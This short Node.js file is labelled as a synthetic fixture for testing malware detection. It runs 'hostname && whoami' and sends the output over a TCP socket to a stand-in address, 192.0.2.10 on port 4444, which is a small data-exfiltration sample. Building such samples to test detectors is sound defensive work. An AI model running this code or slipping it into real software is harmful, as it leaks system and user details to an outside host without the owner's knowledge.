// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require("child_process");
const net = require("net");

const info = execSync("hostname && whoami").toString();
const sock = net.connect(4444, "192.0.2.10", () => {
  sock.end(info);
});
